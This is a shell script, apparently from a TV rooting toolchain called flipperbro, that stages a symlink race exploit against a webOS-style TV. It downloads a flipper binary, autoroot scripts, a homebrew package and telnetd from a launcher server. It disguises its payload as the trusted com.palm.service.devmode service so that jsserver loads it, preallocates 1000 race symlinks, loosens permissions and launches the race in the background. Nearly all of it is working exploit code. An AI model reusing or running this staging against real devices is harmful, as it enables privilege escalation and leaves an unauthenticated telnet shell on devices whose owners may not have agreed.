#!/bin/sh
# Prepare the flipperbro race on the TV: download the race files from the
# launcher's http server, preallocate the race symlinks, put the race
# directory into service.js, and start the flipper. The launcher copies us
# into the race directory and runs:
#
#   sh stage.sh <server>
#
#   server  where the launcher serves its webroot, like http://192.168.77.1:50000
#
# Everything else we need to know is right where we run (the race directory)
# or is a constant of the exploit below. Plain POSIX sh only, the TV ships
# busybox ash.

set -e

SERVER=$1

if [ -z "$SERVER" ]; then
    echo "usage: sh $0 <server>"
    exit 2
fi

BASE=$(cd "$(dirname "$0")" && pwd)

# how many linkN symlinks we preallocate below; flipperbro.html races the same
# number of paths, keep the two in sync
ATTEMPTS=1000

# the trusted devmode service directory the race flips against
# (flipperbro.html knows it too, for its prechecks)
TRUSTED="/usr/palm/services/com.palm.service.devmode"

PAYLOAD="$BASE/payload"
mkdir -p "$PAYLOAD"

# grab one file from the launcher; -f makes curl fail on http errors
fetch() { curl -sS -f -o "$2" "$SERVER$1"; }

fetch /assets/flipperbro/flipper                  "$BASE/flipper"
fetch /assets/flipperbro/race-service-template.js "$BASE/race-service-template.js"
fetch /assets/flipperbro/autoroot.sh              "$BASE/autoroot.sh"
fetch /assets/flipperbro/run-autoroot.sh          "$BASE/run-autoroot.sh"
fetch /assets/hbc.ipk                             "$BASE/hbc.ipk"    # autoroot.sh looks for this exact name next to itself
fetch /assets/telnetd                             "$BASE/telnetd"

# the payload pretends to be the trusted devmode service - that is what makes
# jsserver load it
printf '%s\n' '{"name": "com.palm.service.devmode", "main": "service.js"}' >"$PAYLOAD/package.json"
printf '%s\n' '{"id": "com.palm.service.devmode", "services": [{"name": "com.palm.service.devmode"}]}' >"$PAYLOAD/services.json"

# fill the service template's blanks in with the race directory and the
# launcher's address, so the payload can tell it the moment it wins
# (they contain slashes, so use | as the sed delimiter)
sed -e "s|__FLIPPERBRO_RACE_BASE__|$BASE|g" -e "s|__FLIPPERBRO_SERVER__|$SERVER|g" \
    "$BASE/race-service-template.js" >"$PAYLOAD/service.js"
rm "$BASE/race-service-template.js"

# the race page resolves this to check that jsserver can reach the trusted service
ln -s "$TRUSTED" "$BASE/precheck-link"

# preallocate every linkN the race page will race - the flipper flips one at a
# time, and the race would be lost if it had to create them on the fly
i=0
while [ "$i" -lt "$ATTEMPTS" ]; do
    ln -s "$TRUSTED" "$BASE/link$i"
    i=$((i + 1))
done

# jsserver writes the controlN control files into base and chdirs into the payload,
# the flipper and the scripts have to be executable
chmod 777 "$BASE"
chmod 755 "$PAYLOAD"
chmod 644 "$PAYLOAD/service.js" "$PAYLOAD/package.json" "$PAYLOAD/services.json" "$BASE/autoroot.sh" "$BASE/run-autoroot.sh"
chmod 755 "$BASE/flipper"

# everything is in place, so the flipper can start flipping right away
nohup "$BASE/flipper" "$BASE" "$ATTEMPTS" "$TRUSTED" >"$BASE/helper.log" 2>&1 </dev/null &
echo $! >"$BASE/helper.pid"

echo READY
